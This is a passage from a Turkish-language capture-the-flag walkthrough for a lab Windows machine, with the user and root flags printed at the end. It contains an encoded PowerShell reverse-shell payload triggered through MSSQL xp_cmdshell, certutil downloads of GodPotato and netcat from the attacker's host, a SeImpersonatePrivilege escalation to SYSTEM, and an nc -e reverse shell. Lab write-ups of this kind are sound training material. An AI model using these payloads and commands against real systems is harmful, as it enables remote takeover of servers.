JABUAEMAUABDAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBTAG8AYwBrAGUAdABzAC4AVABDAFAAQwBsAGkAZQBuAHQAKAAnADEAMAAuADEAMAAuADEANAAuADIANAAnACwAIAA0ADQANAA0ACkAOwAKACQATgBlAHQAdwBvAHIAawBTAHQAcgBlAGEAbQAgAD0AIAAkAFQAQwBQAEMAbABpAGUAbgB0AC4ARwBlAHQAUwB0AHIAZQBhAG0AKAApADsACgAkAFMAdAByAGUAYQBtAFcAcgBpAHQAZQByACAAPQAgAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABJAE8ALgBTAHQAcgBlAGEAbQBXAHIAaQB0AGUAcgAoACQATgBlAHQAdwBvAHIAawBTAHQAcgBlAGEAbQApADsACgBmAHUAbgBjAHQAaQBvAG4AIABXAHIAaQB0AGUAVABvAFMAdAByAGUAYQBtACAAKAAkAFMAdAByAGkAbgBnACkAIAB7AAoAIAAgAFsAYgB5AHQAZQBbAF0AXQAkAHMAYwByAGkAcAB0ADoAQgB1AGYAZgBlAHIAIAA9ACAAMAAuAC4AJABUAEMAUABDAGwAaQBlAG4AdAAuAFIAZQBjAGUAaQB2AGUAQgB1AGYAZgBlAHIAUwBpAHoAZQAgAHwAIAAlACAAewAwAH0AOwAKACAAIAAkAFMAdAByAGUAYQBtAFcAcgBpAHQAZQByAC4AVwByAGkAdABlACgAJABTAHQAcgBpAG4AZwAgACsAIAAnAFMASABFAEwATAA+ACAAJwApADsACgAgACAAJABTAHQAcgBlAGEAbQBXAHIAaQB0AGUAcgAuAEYAbAB1AHMAaAAoACkACgB9AAoAVwByAGkAdABlAFQAbwBTAHQAcgBlAGEAbQAgACcAJwA7AAoAdwBoAGkAbABlACgAKAAkAEIAeQB0AGUAcwBSAGUAYQBkACAAPQAgACQATgBlAHQAdwBvAHIAawBTAHQAcgBlAGEAbQAuAFIAZQBhAGQAKAAkAEIAdQBmAGYAZQByACwAIAAwACwAIAAkAEIAdQBmAGYAZQByAC4ATABlAG4AZwB0AGgAKQApACAALQBnAHQAIAAwACkAIAB7AAoAIAAgACQAQwBvAG0AbQBhAG4AZAAgAD0AIAAoAFsAdABlAHgAdAAuAGUAbgBjAG8AZABpAG4AZwBdADoAOgBVAFQARgA4ACkALgBHAGUAdABTAHQAcgBpAG4AZwAoACQAQgB1AGYAZgBlAHIALAAgADAALAAgACQAQgB5AHQAZQBzAFIAZQBhAGQAIAAtACAAMQApADsACgAgACAAJABPAHUAdABwAHUAdAAgAD0AIAB0AHIAeQAgAHsAIABJAG4AdgBvAGsAZQAtAEUAeABwAHIAZQBzAHMAaQBvAG4AIAAkAEMAbwBtAG0AYQBuAGQAIAAyAD4AJgAxACAAfAAgAE8AdQB0AC0AUwB0AHIAaQBuAGcAIAB9ACAAYwBhAHQAYwBoACAAewAgACQAXwAgAHwAIABPAHUAdAAtAFMAdAByAGkAbgBnACAAfQAKACAAIABXAHIAaQB0AGUAVABvAFMAdAByAGUAYQBtACAAKAAkAE8AdQB0AHAAdQB0ACkACgB9AAoAJABTAHQAcgBlAGEAbQBXAHIAaQB0AGUAcgAuAEMAbABvAHMAZQAoACkACgA=
```

**Neden encoded command:** Tırnak/özel karakter kaçışlarından kaynaklanan parse hatalarını tamamen bypass etmenin en garanti yolu — base64 payload hiçbir quoting problemi yaşamadan `-EncodedCommand` ile çalışır.

**Önce listener'ı aç, sonra `xp_cmdshell` ile payload'ı tetikle:**
```bash
rlwrap nc -lvnp 4444
```

```sql
EXEC xp_cmdshell 'powershell.exe -NoProfile -WindowStyle Hidden -NonInteractive -ExecutionPolicy Bypass -EncodedCommand JABUAEMAUABDAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBTAG8AYwBrAGUAdABzAC4AVABDAFAAQwBsAGkAZQBuAHQAKAAnADEAMAAuADEAMAAuADEANAAuADIANAAnACwAIAA0ADQANAA0ACkAOwAKACQATgBlAHQAdwBvAHIAawBTAHQAcgBlAGEAbQAgAD0AIAAkAFQAQwBQAEMAbABpAGUAbgB0AC4ARwBlAHQAUwB0AHIAZQBhAG0AKAApADsACgAkAFMAdAByAGUAYQBtAFcAcgBpAHQAZQByACAAPQAgAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABJAE8ALgBTAHQAcgBlAGEAbQBXAHIAaQB0AGUAcgAoACQATgBlAHQAdwBvAHIAawBTAHQAcgBlAGEAbQApADsACgBmAHUAbgBjAHQAaQBvAG4AIABXAHIAaQB0AGUAVABvAFMAdAByAGUAYQBtACAAKAAkAFMAdAByAGkAbgBnACkAIAB7AAoAIAAgAFsAYgB5AHQAZQBbAF0AXQAkAHMAYwByAGkAcAB0ADoAQgB1AGYAZgBlAHIAIAA9ACAAMAAuAC4AJABUAEMAUABDAGwAaQBlAG4AdAAuAFIAZQBjAGUAaQB2AGUAQgB1AGYAZgBlAHIAUwBpAHoAZQAgAHwAIAAlACAAewAwAH0AOwAKACAAIAAkAFMAdAByAGUAYQBtAFcAcgBpAHQAZQByAC4AVwByAGkAdABlACgAJABTAHQAcgBpAG4AZwAgACsAIAAnAFMASABFAEwATAA+ACAAJwApADsACgAgACAAJABTAHQAcgBlAGEAbQBXAHIAaQB0AGUAcgAuAEYAbAB1AHMAaAAoACkACgB9AAoAVwByAGkAdABlAFQAbwBTAHQAcgBlAGEAbQAgACcAJwA7AAoAdwBoAGkAbABlACgAKAAkAEIAeQB0AGUAcwBSAGUAYQBkACAAPQAgACQATgBlAHQAdwBvAHIAawBTAHQAcgBlAGEAbQAuAFIAZQBhAGQAKAAkAEIAdQBmAGYAZQByACwAIAAwACwAIAAkAEIAdQBmAGYAZQByAC4ATABlAG4AZwB0AGgAKQApACAALQBnAHQAIAAwACkAIAB7AAoAIAAgACQAQwBvAG0AbQBhAG4AZAAgAD0AIAAoAFsAdABlAHgAdAAuAGUAbgBjAG8AZABpAG4AZwBdADoAOgBVAFQARgA4ACkALgBHAGUAdABTAHQAcgBpAG4AZwAoACQAQgB1AGYAZgBlAHIALAAgADAALAAgACQAQgB5AHQAZQBzAFIAZQBhAGQAIAAtACAAMQApADsACgAgACAAJABPAHUAdABwAHUAdAAgAD0AIAB0AHIAeQAgAHsAIABJAG4AdgBvAGsAZQAtAEUAeABwAHIAZQBzAHMAaQBvAG4AIAAkAEMAbwBtAG0AYQBuAGQAIAAyAD4AJgAxACAAfAAgAE8AdQB0AC0AUwB0AHIAaQBuAGcAIAB9ACAAYwBhAHQAYwBoACAAewAgACQAXwAgAHwAIABPAHUAdAAtAFMAdAByAGkAbgBnACAAfQAKACAAIABXAHIAaQB0AGUAVABvAFMAdAByAGUAYQBtACAAKAAkAE8AdQB0AHAAdQB0ACkACgB9AAoAJABTAHQAcgBlAGEAbQBXAHIAaQB0AGUAcgAuAEMAbABvAHMAZQAoACkACgA=';
```

```text
listening on [any] 4444 ...
connect to [10.10.14.24] from (UNKNOWN) [10.129.141.79] 56757
SHELL> whoami
breach\svc_mssql
```

---

## 11. Privilege Escalation — GodPotato (SeImpersonatePrivilege)

`SeImpersonatePrivilege` zaten etkin olduğunu doğrulamıştık. Bu yetki, bir servisin COM/DCOM üzerinden bir SYSTEM token'ı impersonate edebilmesine izin verir — **GodPotato** tam olarak bunu silah haline getiriyor.

**Yazılabilir `C:\share` dizinine araçları indir (Kali'de `python3 -m http.server 80` açıkken):**
```cmd
certutil -urlcache -split -f http://10.10.14.24/GodPotato-NET4.exe C:\share\gp.exe
certutil -urlcache -split -f http://10.10.14.24/nc.exe C:\share\nc.exe
```

```text
****  Online  ****
CertUtil: -URLCache command completed successfully.
```

**Doğrula:**
```cmd
C:\share\gp.exe -cmd "cmd /c whoami"
```

```text
[*] CombaseModule: 0x140714077126656
[*] HookRPC
[*] Start PipeServer
[*] Trigger RPCSS
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 936 Token:0x748  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 1448
nt authority\system
```

**SYSTEM context'inde reverse shell al:**
```cmd
C:\share\gp.exe -cmd "cmd /c C:\share\nc.exe -e cmd.exe 10.10.14.24 4444"
```

```bash
rlwrap nc -nvlp 4444
```

```text
listening on [any] 4444 ...
connect to [10.10.14.24] from (UNKNOWN) [10.129.141.79] 56825
Microsoft Windows [Version 10.0.20348.558]
(c) Microsoft Corporation. All rights reserved.

C:\share>whoami
nt authority\system
```

---

## 12. Root Flag

```cmd
cd C:\Users\Administrator\Desktop
dir
```

```text
 Directory of C:\Users\Administrator\Desktop
04/17/2025  12:37 AM                32 root.txt
```

```cmd
type root.txt
```

```text
fc98f418f94f8cdb9a30ef026fe64345
```

---

**User Flag:** `55d33e52bc5fa7a687b9f0dcfa103dda`
**Root Flag:** `fc98f418f94f8cdb9a30ef026fe64345`
